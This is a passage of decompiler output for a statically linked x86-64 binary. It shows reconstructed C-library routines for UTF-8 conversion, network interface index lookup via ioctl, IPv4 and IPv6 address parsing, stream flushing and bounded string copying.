  long *in_FS_OFFSET;
  undefined1 auVar10 [16];
  
  puVar4 = (uint *)*param_2;
  pbVar7 = param_3;
  if ((param_4 == (uint *)0x0) || (uVar8 = *param_4, uVar8 == 0)) {
    if (**(long **)(*in_FS_OFFSET + 0xa8) != 0) {
      if (param_1 == (undefined1 (*) [16])0x0) goto LAB_00411dd5;
      goto LAB_00411d26;
    }
    if (param_1 == (undefined1 (*) [16])0x0) {
      pbVar7 = (byte *)FUN_0040da80();
      return pbVar7;
    }
    if (param_3 != (byte *)0x0) {
      do {
        uVar8 = *puVar4;
        if ((byte)uVar8 == 0) {
          *(undefined4 *)*param_1 = 0;
          *param_2 = 0;
          return param_3 + -(long)pbVar7;
        }
        puVar4 = (uint *)((long)puVar4 + 1);
        *(uint *)*param_1 = (int)(char)(byte)uVar8 & 0xdfff;
        pbVar7 = pbVar7 + -1;
        param_1 = (undefined1 (*) [16])(*param_1 + 4);
      } while (pbVar7 != (byte *)0x0);
    }
LAB_00411f20:
    *param_2 = puVar4;
    return param_3;
  }
  bVar2 = (byte)*puVar4;
  uVar9 = ((int)uVar8 >> 0x1a) + (uint)(bVar2 >> 3) | (bVar2 >> 3) - 0x10;
  if (param_1 == (undefined1 (*) [16])0x0) {
    if (uVar9 < 8) {
      do {
        if ((uVar8 & 0x2000000) == 0) {
          puVar4 = (uint *)((long)puVar4 + 1);
        }
        else {
          if (0x3f < *(byte *)((long)puVar4 + 1) - 0x80) break;
          if ((uVar8 & 0x80000) == 0) {
            puVar4 = (uint *)((long)puVar4 + 2);
          }
          else {
            if (0x3f < *(byte *)((long)puVar4 + 2) - 0x80) break;
            puVar4 = (uint *)((long)puVar4 + 3);
          }
        }
        pbVar7 = pbVar7 + -1;
LAB_00411dd5:
        while (bVar2 = (byte)*puVar4, puVar5 = puVar4, bVar2 - 1 < 0x7f) {
          if ((((ulong)puVar4 & 3) == 0) && (((*puVar4 + 0xfefefeff | *puVar4) & 0x80808080) == 0))
          {
            do {
              puVar1 = puVar5 + 1;
              puVar5 = puVar5 + 1;
            } while (((*puVar1 + 0xfefefeff | *puVar1) & 0x80808080) == 0);
            bVar2 = (byte)*puVar5;
            pbVar7 = (byte *)(((long)pbVar7 - (long)puVar5) + (long)puVar4);
            if (0x7e < bVar2 - 1) break;
          }
          puVar4 = (uint *)((long)puVar5 + 1);
          pbVar7 = pbVar7 + -1;
        }
        if (0x32 < bVar2 - 0xc2) goto LAB_00411def;
        uVar8 = *(uint *)(&DAT_00414420 + (ulong)(bVar2 - 0xc2) * 4);
        uVar9 = (uint)(*(byte *)((long)puVar5 + 1) >> 3);
        if (7 < (uVar9 - 0x10 | ((int)uVar8 >> 0x1a) + uVar9)) goto code_r0x00411f01;
        puVar4 = (uint *)((long)puVar5 + 1);
      } while( true );
    }
    goto LAB_00411f10;
  }
  *param_4 = 0;
  if (uVar9 < 8) {
    do {
      uVar8 = bVar2 - 0x80 | uVar8 << 6;
      if ((int)uVar8 < 0) {
        uVar9 = *(byte *)((long)puVar4 + 1) - 0x80;
        if (0x3f < uVar9) {
LAB_00412038:
          puVar4 = (uint *)((long)puVar4 + -1);
          goto LAB_00411eb8;
        }
        uVar8 = uVar8 << 6 | uVar9;
        if ((int)uVar8 < 0) {
          uVar9 = *(byte *)((long)puVar4 + 2) - 0x80;
          if (0x3f < uVar9) goto LAB_00412038;
          puVar4 = (uint *)((long)puVar4 + 3);
          uVar8 = uVar8 << 6 | uVar9;
        }
        else {
          puVar4 = (uint *)((long)puVar4 + 2);
        }
      }
      else {
        puVar4 = (uint *)((long)puVar4 + 1);
      }
      *(uint *)*param_1 = uVar8;
      param_1 = (undefined1 (*) [16])(*param_1 + 4);
      pbVar7 = pbVar7 + -1;
LAB_00411d26:
      if (pbVar7 == (byte *)0x0) goto LAB_00411f20;
      bVar2 = (byte)*puVar4;
      while (uVar8 = (uint)bVar2, bVar2 - 1 < 0x7f) {
        if ((((ulong)puVar4 & 3) == 0) && (puVar5 = puVar4, pauVar6 = param_1, (byte *)0x4 < pbVar7)
           ) {
          do {
            puVar4 = puVar5;
            param_1 = pauVar6;
            if (((*puVar5 + 0xfefefeff | *puVar5) & 0x80808080) != 0) break;
            param_1 = pauVar6 + 1;
            pbVar7 = pbVar7 + -4;
            puVar4 = puVar5 + 1;
            auVar10._9_3_ = 0;
            auVar10[8] = *(byte *)((long)puVar5 + 2);
            auVar10[4] = *(byte *)((long)puVar5 + 1);
            auVar10._0_4_ = uVar8;
            auVar10._5_3_ = 0;
            auVar10[0xc] = *(byte *)((long)puVar5 + 3);
            auVar10._13_3_ = 0;
            *pauVar6 = auVar10;
            uVar8 = (uint)(byte)*puVar4;
            puVar5 = puVar4;
            pauVar6 = param_1;
          } while ((byte *)0x4 < pbVar7);
          if (0x7e < uVar8 - 1) break;
        }
        *(uint *)*param_1 = uVar8;
        puVar4 = (uint *)((long)puVar4 + 1);
        pbVar7 = pbVar7 + -1;
        if (pbVar7 == (byte *)0x0) goto LAB_00411f20;
        param_1 = (undefined1 (*) [16])(*param_1 + 4);
        bVar2 = *(byte *)puVar4;
      }
      if (0x32 < uVar8 - 0xc2) {
        if ((byte)*puVar4 == 0) goto LAB_00411e9a;
        puVar3 = (undefined4 *)FUN_00402840();
        *puVar3 = 0x54;
        goto LAB_00411d97;
      }
      bVar2 = *(byte *)((long)puVar4 + 1);
      uVar8 = *(uint *)(&DAT_00414420 + (ulong)(uVar8 - 0xc2) * 4);
      if (7 < ((bVar2 >> 3) - 0x10 | ((int)uVar8 >> 0x1a) + (uint)(bVar2 >> 3)))
      goto code_r0x00411e91;
      puVar4 = (uint *)((long)puVar4 + 1);
    } while( true );
  }
  puVar4 = (uint *)((long)puVar4 + -1);
LAB_00411eb8:
  puVar3 = (undefined4 *)FUN_00402840();
  *puVar3 = 0x54;
LAB_00411d97:
  *param_2 = puVar4;
  return (byte *)0xffffffffffffffff;
code_r0x00411e91:
  if ((uVar8 == 0) && ((byte)*puVar4 == 0)) {
LAB_00411e9a:
    *(undefined4 *)*param_1 = 0;
    *param_2 = 0;
LAB_00411dfb:
    return param_3 + -(long)pbVar7;
  }
  goto LAB_00411eb8;
code_r0x00411f01:
  if (uVar8 == 0) {
LAB_00411def:
    if ((byte)*puVar5 == 0) goto LAB_00411dfb;
  }
LAB_00411f10:
  puVar3 = (undefined4 *)FUN_00402840();
  *puVar3 = 0x54;
  return (byte *)0xffffffffffffffff;
}

// ---- FUN_004120e0 @ 004120e0 ----

undefined8 FUN_004120e0(uint *param_1,uint param_2)

{
  byte bVar1;
  undefined4 *puVar2;
  byte bVar3;
  long *in_FS_OFFSET;
  
  if (param_1 != (uint *)0x0) {
    bVar3 = (byte)param_2;
    if (0x7f < param_2) {
      if (**(long **)(*in_FS_OFFSET + 0xa8) == 0) {
        if (param_2 - 0xdf80 < 0x80) {
          *(byte *)param_1 = bVar3;
          return 1;
        }
      }
      else {
        bVar1 = (byte)((int)param_2 >> 6);
        if (param_2 < 0x800) {
          *(byte *)((long)param_1 + 1) = bVar3 & 0x3f | 0x80;
          *(byte *)param_1 = bVar1 | 0xc0;
          return 2;
        }
        if ((param_2 - 0xe000 < 0x2000) || (param_2 < 0xd800)) {
          *(byte *)param_1 = (byte)((int)param_2 >> 0xc) | 0xe0;
          *(byte *)((long)param_1 + 2) = bVar3 & 0x3f | 0x80;
          *(byte *)((long)param_1 + 1) = bVar1 & 0x3f | 0x80;
          return 3;
        }
        if (param_2 - 0x10000 < 0x100000) {
          *param_1 = (((param_2 & 0x3f) << 8 | (int)param_2 >> 6 & 0x3fU) << 8 |
                     (int)param_2 >> 0xc & 0x3fU) << 8 | (int)param_2 >> 0x12 & 0xffU | DAT_00413f20
          ;
          return 4;
        }
      }
      puVar2 = (undefined4 *)FUN_00402840();
      *puVar2 = 0x54;
      return 0xffffffffffffffff;
    }
    *(byte *)param_1 = bVar3;
  }
  return 1;
}

// ---- FUN_00412220 @ 00412220 ----

undefined4 FUN_00412220(undefined8 param_1)

{
  int iVar1;
  long in_FS_OFFSET;
  undefined1 local_48 [16];
  undefined4 local_38;
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = FUN_00408d00(1,0x80002,0);
  if (-1 < iVar1) {
    FUN_00412950(local_48,param_1,0x10);
    iVar1 = FUN_004129e0(iVar1,0x8933,local_48);
    syscall();
    if (-1 < iVar1) goto LAB_0041229a;
  }
  local_38 = 0;
LAB_0041229a:
  if (local_20 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return local_38;
}

// ---- FUN_004122c0 @ 004122c0 ----

undefined8 FUN_004122c0(char *param_1,long param_2)

{
  char cVar1;
  undefined8 uVar2;
  int iVar3;
  long lVar4;
  long in_FS_OFFSET;
  char *local_108;
  undefined1 local_100 [16];
  undefined1 local_f0 [16];
  long local_88;
  
  lVar4 = 0;
  local_88 = *(long *)(in_FS_OFFSET + 0x28);
  local_100 = (undefined1  [16])0x0;
  local_f0 = (undefined1  [16])0x0;
  do {
    uVar2 = FUN_0040cfb0(param_1,&local_108,0);
    *(undefined8 *)(local_100 + lVar4 * 8) = uVar2;
    if ((local_108 == param_1) ||
       (((cVar1 = *local_108, cVar1 != '\0' && (cVar1 != '.')) || (9 < (int)*param_1 - 0x30U))))
    break;
    if (cVar1 == '\0') {
      iVar3 = (int)lVar4;
      if (iVar3 == 1) {
LAB_004123dd:
        local_f0._0_8_ = local_100._8_8_ & 0xffff;
        local_100._8_8_ = (ulong)local_100._8_8_ >> 0x10;
LAB_004123ec:
        local_f0._8_8_ = local_f0._0_8_ & 0xff;
        local_f0._0_8_ = (ulong)local_f0._0_8_ >> 8;
      }
      else {
        if (iVar3 == 2) goto LAB_004123ec;
        if (iVar3 == 0) {
          local_100._8_8_ = ZEXT48(local_100._0_4_ & 0xffffff);
          local_100._0_8_ = (ulong)local_100._0_8_ >> 0x18;
          goto LAB_004123dd;
        }
      }
      lVar4 = 0;
      goto LAB_0041239b;
    }
    lVar4 = lVar4 + 1;
    param_1 = local_108 + 1;
  } while (lVar4 != 4);
LAB_00412358:
  uVar2 = 0;
  goto LAB_0041235a;
  while( true ) {
    *(char *)(param_2 + lVar4) = (char)*(ulong *)(local_100 + lVar4 * 8);
    lVar4 = lVar4 + 1;
    if (lVar4 == 4) break;
LAB_0041239b:
    if (0xff < *(ulong *)(local_100 + lVar4 * 8)) goto LAB_00412358;
  }
  uVar2 = 1;
LAB_0041235a:
  if (local_88 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return uVar2;
}

// ---- FUN_00412430 @ 00412430 ----

ulong FUN_00412430(int param_1,char *param_2,undefined8 *param_3)

{
  undefined2 *puVar1;
  char cVar2;
  char cVar3;
  char cVar6;
  short sVar14;
  ushort uVar15;
  short sVar16;
  short sVar17;
  short sVar18;
  short sVar19;
  ulong uVar20;
  ulong uVar21;
  ulong uVar22;
  uint uVar23;
  long lVar24;
  undefined4 *puVar25;
  ulong uVar26;
  int iVar27;
  char *pcVar28;
  int iVar29;
  long lVar30;
  uint uVar31;
  uint uVar32;
  long in_FS_OFFSET;
  bool bVar33;
  undefined2 uVar34;
  undefined1 auVar37 [12];
  undefined1 auVar39 [16];
  undefined1 auVar46 [16];
  undefined8 local_28;
  undefined8 local_20;
  long local_10;
  char cVar4;
  char cVar5;
  char cVar7;
  char cVar8;
  char cVar9;
  char cVar10;
  char cVar11;
  char cVar12;
  byte bVar13;
  undefined3 uVar35;
  undefined4 uVar36;
  undefined1 auVar40 [16];
  undefined1 auVar41 [16];
  undefined1 auVar42 [16];
  undefined1 auVar38 [16];
  undefined1 auVar43 [16];
  undefined1 auVar44 [16];
  undefined1 auVar45 [16];
  undefined1 auVar47 [16];
  undefined1 auVar48 [16];
  undefined1 auVar49 [16];
  undefined1 auVar50 [16];
  undefined1 auVar51 [16];
  undefined1 auVar52 [16];
  undefined1 auVar53 [16];
  undefined1 auVar54 [16];
  undefined1 auVar55 [16];
  undefined1 auVar56 [16];
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  if (param_1 == 2) {
    lVar30 = 0;
    do {
      lVar24 = 0;
      iVar27 = 0;
      do {
        pcVar28 = param_2 + lVar24;
        if (9 < (int)*pcVar28 - 0x30U) {
          iVar29 = (int)lVar24;
          if (iVar29 == 0) goto LAB_00412521;
          if (iVar29 == 1) goto LAB_004125b2;
          iVar29 = 2;
          goto LAB_004125a9;
        }
        lVar24 = lVar24 + 1;
        iVar27 = *pcVar28 + -0x30 + iVar27 * 10;
      } while (lVar24 != 3);
      iVar29 = 3;
LAB_004125a9:
      if (*param_2 == '0') break;
LAB_004125b2:
      if (0xff < iVar27) break;
      *(char *)((long)param_3 + lVar30) = (char)iVar27;
      if (param_2[iVar29] == '\0') {
        uVar26 = (ulong)((int)lVar30 == 3);
        goto LAB_00412523;
      }
      if (param_2[iVar29] != '.') break;
      lVar30 = lVar30 + 1;
      param_2 = param_2 + (long)iVar29 + 1;
    } while (lVar30 != 4);
  }
  else {
    if (param_1 != 10) {
      puVar25 = (undefined4 *)FUN_00402840();
      *puVar25 = 0x61;
      uVar26 = 0xffffffff;
      goto LAB_00412523;
    }
    cVar2 = *param_2;
    if (cVar2 != ':') {
LAB_0041246e:
      uVar32 = 0xffffffff;
      uVar23 = 0;
      do {
        bVar33 = uVar32 == 0xffffffff;
        pcVar28 = param_2;
        uVar31 = uVar23;
        if ((cVar2 == ':') && (bVar33)) {
          *(undefined2 *)((long)&local_28 + (ulong)(uVar23 & 7) * 2) = 0;
          pcVar28 = param_2 + 1;
          if (param_2[1] == '\0') {
            bVar33 = false;
            goto LAB_004126ea;
          }
          if (uVar23 == 7) goto LAB_00412521;
          uVar31 = uVar23 + 1;
          bVar33 = false;
          uVar32 = uVar23;
        }
        lVar30 = 0;
        iVar27 = 0;
        do {
          uVar34 = (undefined2)iVar27;
          uVar23 = (int)pcVar28[lVar30] - 0x30;
          if (9 < uVar23) {
            iVar29 = (int)(char)(pcVar28[lVar30] | 0x20);
            if (5 < iVar29 - 0x61U) {
              lVar24 = (long)(int)lVar30;
              if ((int)lVar30 == 0) goto LAB_00412521;
              goto LAB_004124fa;
            }
            uVar23 = iVar29 - 0x57;
          }
          lVar30 = lVar30 + 1;
          iVar27 = iVar27 * 0x10 + uVar23;
          uVar34 = (undefined2)iVar27;
        } while (lVar30 != 4);
        lVar24 = 4;
LAB_004124fa:
        *(undefined2 *)((long)&local_28 + (ulong)(uVar31 & 7) * 2) = uVar34;
        cVar2 = pcVar28[lVar24];
        if (cVar2 == '\0') {
          if ((uVar32 == 0xffffffff) && (uVar31 != 7)) goto LAB_00412521;
          bVar33 = false;
          goto LAB_00412648;
        }
        if (uVar31 == 7) goto LAB_00412521;
        if (cVar2 != ':') goto LAB_00412792;
        param_2 = pcVar28 + lVar24 + 1;
        uVar23 = uVar31 + 1;
        cVar2 = *param_2;
      } while( true );
    }
    if (param_2[1] == ':') {
      param_2 = param_2 + 1;
      cVar2 = ':';
      goto LAB_0041246e;
    }
  }
  goto LAB_00412521;
LAB_00412792:
  if ((cVar2 == '.') && ((5 < (int)uVar31 || (!bVar33)))) {
    uVar31 = uVar31 + 1;
    bVar33 = true;
    *(undefined2 *)((long)&local_28 + (ulong)(uVar31 & 7) * 2) = 0;
LAB_00412648:
    uVar23 = uVar32;
    if (uVar32 != 0xffffffff) {
LAB_004126ea:
      lVar30 = (long)(int)uVar23 * 2;
      puVar1 = (undefined2 *)((long)&local_28 + lVar30);
      FUN_0040e252((long)&local_20 + ((long)(int)uVar23 - (long)(int)uVar31) * 2 + 6,puVar1,
                   (long)(int)((uVar31 - uVar23) * 2 + 2));
      if ((int)uVar31 < 7) {
        lVar24 = 1;
        iVar27 = -uVar31 + 7;
        *puVar1 = 0;
        if (1 < iVar27) {
          if ((-uVar31 + 6 & 1) != 0) {
            *(undefined2 *)((long)&local_28 + lVar30 + 2) = 0;
            lVar24 = 2;
            if (iVar27 < 3) goto LAB_00412655;
          }
          do {
            puVar1[lVar24] = 0;
            *(undefined2 *)((long)&local_28 + lVar24 * 2 + lVar30 + 2) = 0;
            lVar24 = lVar24 + 2;
          } while ((int)lVar24 < iVar27);
        }
      }
    }
LAB_00412655:
    uVar26 = 1;
    uVar20 = DAT_00413f48 & local_28;
    uVar21 = DAT_00413f48 & local_20;
    uVar22 = CONCAT26((ushort)(local_28 >> 0x38),
                      CONCAT24((ushort)(local_28 >> 0x20) >> 8,
                               CONCAT22((ushort)(local_28 >> 0x10) >> 8,(ushort)local_28 >> 8))) &
             DAT_00413f48;
    sVar14 = (short)uVar20;
    sVar16 = (short)(uVar20 >> 0x10);
    sVar17 = (short)(uVar20 >> 0x20);
    sVar18 = (short)(uVar20 >> 0x30);
    sVar19 = (short)uVar21;
    cVar2 = (0 < sVar19) * (sVar19 < 0x100) * (char)uVar21 - (0xff < sVar19);
    sVar19 = (short)(uVar21 >> 0x10);
    cVar3 = (0 < sVar19) * (sVar19 < 0x100) * (char)(uVar21 >> 0x10) - (0xff < sVar19);
    sVar19 = (short)(uVar21 >> 0x20);
    cVar4 = (0 < sVar19) * (sVar19 < 0x100) * (char)(uVar21 >> 0x20) - (0xff < sVar19);
    sVar19 = (short)(uVar21 >> 0x30);
    cVar5 = (0 < sVar19) * (sVar19 < 0x100) * (char)(uVar21 >> 0x30) - (0xff < sVar19);
    uVar21 = DAT_00413f48 &
             CONCAT26((ushort)(local_20 >> 0x38),
                      CONCAT24((ushort)(local_20 >> 0x20) >> 8,
                               CONCAT22((ushort)(local_20 >> 0x10) >> 8,(ushort)local_20 >> 8)));
    uVar15 = (ushort)uVar22;
    cVar6 = (uVar15 != 0) * (uVar15 < 0x100) * (char)uVar22 - (0xff < uVar15);
    uVar15 = (ushort)(uVar22 >> 0x10);
    cVar7 = (uVar15 != 0) * (uVar15 < 0x100) * (char)(uVar22 >> 0x10) - (0xff < uVar15);
    uVar34 = CONCAT11(cVar7,cVar6);
    uVar15 = (ushort)(uVar22 >> 0x20);
    cVar8 = (uVar15 != 0) * (uVar15 < 0x100) * (char)(uVar22 >> 0x20) - (0xff < uVar15);
    uVar35 = CONCAT12(cVar8,uVar34);
    uVar15 = (ushort)(uVar22 >> 0x30);
    cVar9 = (uVar15 != 0) * (uVar15 < 0x100) * (char)(uVar22 >> 0x30) - (0xff < uVar15);
    uVar36 = CONCAT13(cVar9,uVar35);
    uVar15 = (ushort)uVar21;
    cVar10 = (uVar15 != 0) * (uVar15 < 0x100) * (char)uVar21 - (0xff < uVar15);
    uVar15 = (ushort)(uVar21 >> 0x10);
    cVar11 = (uVar15 != 0) * (uVar15 < 0x100) * (char)(uVar21 >> 0x10) - (0xff < uVar15);
    uVar15 = (ushort)(uVar21 >> 0x20);
    cVar12 = (uVar15 != 0) * (uVar15 < 0x100) * (char)(uVar21 >> 0x20) - (0xff < uVar15);
    uVar15 = (ushort)(uVar21 >> 0x30);
    bVar13 = (uVar15 != 0) * (uVar15 < 0x100) * (char)(uVar21 >> 0x30) - (0xff < uVar15);
    auVar37._0_8_ = CONCAT44((uint)bVar13 << 0x18,uVar36);
    auVar37._8_4_ = uVar36;
    auVar38._12_4_ = uVar36;
    auVar38._0_12_ = auVar37;
    auVar45._0_14_ = auVar38._0_14_;
    auVar45[0xe] = bVar13;
    auVar45[0xf] = cVar5;
    auVar44._14_2_ = auVar45._14_2_;
    auVar44._0_13_ = auVar38._0_13_;
    auVar44[0xd] = cVar4;
    auVar43._13_3_ = auVar44._13_3_;
    auVar43[0xc] = cVar12;
    auVar43._0_12_ = auVar37;
    auVar42._12_4_ = auVar43._12_4_;
    auVar42._0_11_ = auVar37._0_11_;
    auVar42[0xb] = cVar3;
    auVar41._11_5_ = auVar42._11_5_;
    auVar41._0_10_ = auVar37._0_10_;
    auVar41[10] = cVar11;
    auVar40._10_6_ = auVar41._10_6_;
    auVar40._0_9_ = auVar37._0_9_;
    auVar40[9] = cVar2;
    auVar39._9_7_ = auVar40._9_7_;
    auVar39[8] = cVar10;
    auVar39._0_8_ = auVar37._0_8_;
    auVar56[0xe] = bVar13;
    auVar56._0_14_ = auVar45._0_14_;
    auVar56[0xf] = cVar5;
    auVar55._14_2_ = auVar56._14_2_;
    auVar55[0xd] = cVar4;
    auVar55._0_13_ = auVar44._0_13_;
    auVar54._13_3_ = auVar55._13_3_;
    auVar54[0xc] = cVar12;
    auVar54._0_12_ = auVar37;
    auVar53._12_4_ = auVar54._12_4_;
    auVar53[0xb] = cVar3;
    auVar53._0_11_ = auVar42._0_11_;
    auVar52._11_5_ = auVar53._11_5_;
    auVar52[10] = cVar11;
    auVar52._0_10_ = auVar41._0_10_;
    auVar51._10_6_ = auVar52._10_6_;
    auVar51[9] = cVar2;
    auVar51._0_9_ = auVar40._0_9_;
    auVar50._9_7_ = auVar51._9_7_;
    auVar50[8] = cVar10;
    auVar50._0_8_ = auVar37._0_8_;
    auVar49._8_8_ = auVar50._8_8_;
    auVar49[7] = (0 < sVar18) * (sVar18 < 0x100) * (char)(uVar20 >> 0x30) - (0xff < sVar18);
    auVar49[6] = cVar9;
    auVar49[5] = (0 < sVar17) * (sVar17 < 0x100) * (char)(uVar20 >> 0x20) - (0xff < sVar17);
    auVar49[4] = cVar8;
    auVar49._0_4_ = uVar36;
    auVar48._4_12_ = auVar49._4_12_;
    auVar48[3] = (0 < sVar16) * (sVar16 < 0x100) * (char)(uVar20 >> 0x10) - (0xff < sVar16);
    auVar48._0_3_ = uVar35;
    auVar47._3_13_ = auVar48._3_13_;
    auVar47[2] = cVar7;
    auVar47._0_2_ = uVar34;
    auVar46._2_14_ = auVar47._2_14_;
    auVar46[1] = (0 < sVar14) * (sVar14 < 0x100) * (char)uVar20 - (0xff < sVar14);
    auVar46[0] = cVar6;
    *param_3 = auVar46._0_8_;
    param_3[1] = auVar39._8_8_;
    if (bVar33) {
      iVar27 = FUN_00412430(2,pcVar28,(long)param_3 + 0xc);
      uVar26 = (ulong)(iVar27 == 1);
    }
    goto LAB_00412523;
  }
LAB_00412521:
  uVar26 = 0;
LAB_00412523:
  if (local_10 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return uVar26;
}

// ---- FUN_004127d0 @ 004127d0 ----

void FUN_004127d0(long param_1)

{
  if (param_1 == 0) {
    return;
  }
  if (-1 < *(int *)(param_1 + 0x8c)) {
    FUN_004108b0();
  }
  if (*(long *)(param_1 + 0x28) != *(long *)(param_1 + 0x38)) {
    (**(code **)(param_1 + 0x48))(param_1,0,0);
  }
  if (*(long *)(param_1 + 8) != *(long *)(param_1 + 0x10)) {
    (**(code **)(param_1 + 0x50))(param_1,*(long *)(param_1 + 8) - *(long *)(param_1 + 0x10),1);
    return;
  }
  return;
}

// ---- FUN_00412850 @ 00412850 ----

void FUN_00412850(void)

{
  long lVar1;
  long *plVar2;
  
  plVar2 = (long *)FUN_00412930();
  for (lVar1 = *plVar2; lVar1 != 0; lVar1 = *(long *)(lVar1 + 0x70)) {
    FUN_004127d0(lVar1);
  }
  FUN_004127d0(DAT_00416780);
  FUN_004127d0(DAT_00416780);
  FUN_004127d0(PTR_DAT_00416008);
  return;
}

// ---- FUN_004128b0 @ 004128b0 ----

int FUN_004128b0(uint *param_1)

{
  uint uVar1;
  
  param_1[0x22] = param_1[0x22] - 1 | param_1[0x22];
  if (*(long *)(param_1 + 10) != *(long *)(param_1 + 0xe)) {
    (**(code **)(param_1 + 0x12))(param_1,0,0);
  }
  uVar1 = *param_1;
  param_1[0xe] = 0;
  param_1[0xf] = 0;
  *(undefined1 (*) [16])(param_1 + 8) = (undefined1  [16])0x0;
  if ((uVar1 & 4) == 0) {
    *(long *)(param_1 + 2) = *(long *)(param_1 + 0x18) + *(long *)(param_1 + 0x16);
    *(long *)(param_1 + 4) = *(long *)(param_1 + 0x18) + *(long *)(param_1 + 0x16);
    return -(uVar1 >> 4 & 1);
  }
  *param_1 = uVar1 | 0x20;
  return -1;
}

// ---- FUN_00412930 @ 00412930 ----

undefined * FUN_00412930(void)

{
  FUN_0040e340(&DAT_00416788);
  return &DAT_00416790;
}

// ---- FUN_00412950 @ 00412950 ----

undefined8 FUN_00412950(undefined8 param_1)

{
  FUN_00412a80();
  return param_1;
}

// ---- FUN_00412970 @ 00412970 ----

undefined1  [16] FUN_00412970(int param_1,int param_2,undefined8 param_3,undefined8 param_4)

{
  int iVar1;
  undefined8 extraout_RDX;
  undefined1 auVar2 [16];
  undefined1 auVar3 [16];
  undefined1 auVar4 [16];
  undefined8 uVar5;
  
  if (param_1 == 3) {
    auVar4._8_8_ = param_3;
    auVar4._0_8_ = 0x16;
    return auVar4;
  }
  if (param_1 != 0 || param_2 != 0) {
    uVar5 = 0;
    iVar1 = thunk_FUN_0040e470(0xe6,(long)param_1,(long)param_2,param_3,param_4,0);
    auVar2._0_4_ = -iVar1;
    auVar2._4_4_ = 0;
    auVar2._8_8_ = uVar5;
    return auVar2;
  }
  iVar1 = thunk_FUN_0040e470(0x23,param_3,param_4,0,0,0,0);
  auVar3._0_4_ = -iVar1;
  auVar3._4_4_ = 0;
  auVar3._8_8_ = extraout_RDX;
  return auVar3;
}

// ---- FUN_004129e0 @ 004129e0 ----

void FUN_004129e0(undefined8 param_1,int param_2)

{
  long lVar1;
  long in_FS_OFFSET;
  
  lVar1 = *(long *)(in_FS_OFFSET + 0x28);
  syscall();
  FUN_00402b60(0x10,(long)param_2);
  if (lVar1 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_004027a0();
}

// ---- FUN_00412a80 @ 00412a80 ----

ulong * FUN_00412a80(ulong *param_1,ulong *param_2,ulong param_3)

{
  ulong uVar1;
  
  if ((((uint)param_1 ^ (uint)param_2) & 7) == 0) {
    for (; ((ulong)param_2 & 7) != 0; param_2 = (ulong *)((long)param_2 + 1)) {
      if (param_3 == 0) goto LAB_00412ad7;
      uVar1 = *param_2;
      *(char *)param_1 = (char)uVar1;
      if ((char)uVar1 == '\0') goto LAB_00412b19;
      param_3 = param_3 - 1;
      param_1 = (ulong *)((long)param_1 + 1);
    }
    if (param_3 == 0) goto LAB_00412ad7;
LAB_00412b19:
    if ((char)*param_2 == '\0') goto LAB_00412ad7;
    if (7 < param_3) {
      do {
        uVar1 = *param_2;
        if ((uVar1 + 0xfefefefefefefeff & ~uVar1 & 0x8080808080808080) != 0) goto LAB_00412ace;
        param_3 = param_3 - 8;
        *param_1 = uVar1;
        param_2 = param_2 + 1;
        param_1 = param_1 + 1;
      } while (7 < param_3);
      goto LAB_00412a9e;
    }
  }
  else {
LAB_00412a9e:
    if (param_3 == 0) goto LAB_00412ad7;
  }
LAB_00412ace:
  do {
    uVar1 = *param_2;
    *(char *)param_1 = (char)uVar1;
    if ((char)uVar1 == '\0') break;
    param_2 = (ulong *)((long)param_2 + 1);
    param_1 = (ulong *)((long)param_1 + 1);
    param_3 = param_3 - 1;
  } while (param_3 != 0);
LAB_00412ad7:
  FUN_0040e277(param_1,0);
  return param_1;
}

// ---- FUN_00412b80 @ 00412b80 ----

undefined8 FUN_00412b80(void)

{
  undefined8 in_RAX;
  
  return in_RAX;
}
